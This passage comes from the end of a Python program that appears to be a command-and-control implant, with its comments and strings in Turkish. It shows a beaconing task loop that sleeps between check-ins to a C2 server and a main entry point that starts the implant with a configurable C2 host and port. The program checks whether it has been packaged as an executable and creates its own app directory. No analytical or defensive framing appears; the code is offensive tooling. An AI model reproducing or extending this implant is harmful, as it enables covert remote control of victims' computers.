                    results.put({"type": "note", "data": "implant kapaniyor"})
                    die_flag.set()
            except Exception as e:
                results.put({"type": "note", "data": f"gorev hatasi: {e}"})
        time.sleep(BEACON_INTERVAL)


if __name__ == "__main__":
    try:
        apply_c2_arg()
        dbg(f"implant basladi (C2_HOST={C2_HOST}:{C2_PORT}, "
            f"arg={C2_URL_ARG}, frozen={getattr(sys, 'frozen', False)})")
        os.makedirs(APP_DIR, exist_ok=True)
        run()
    except KeyboardInterrupt:
        pass
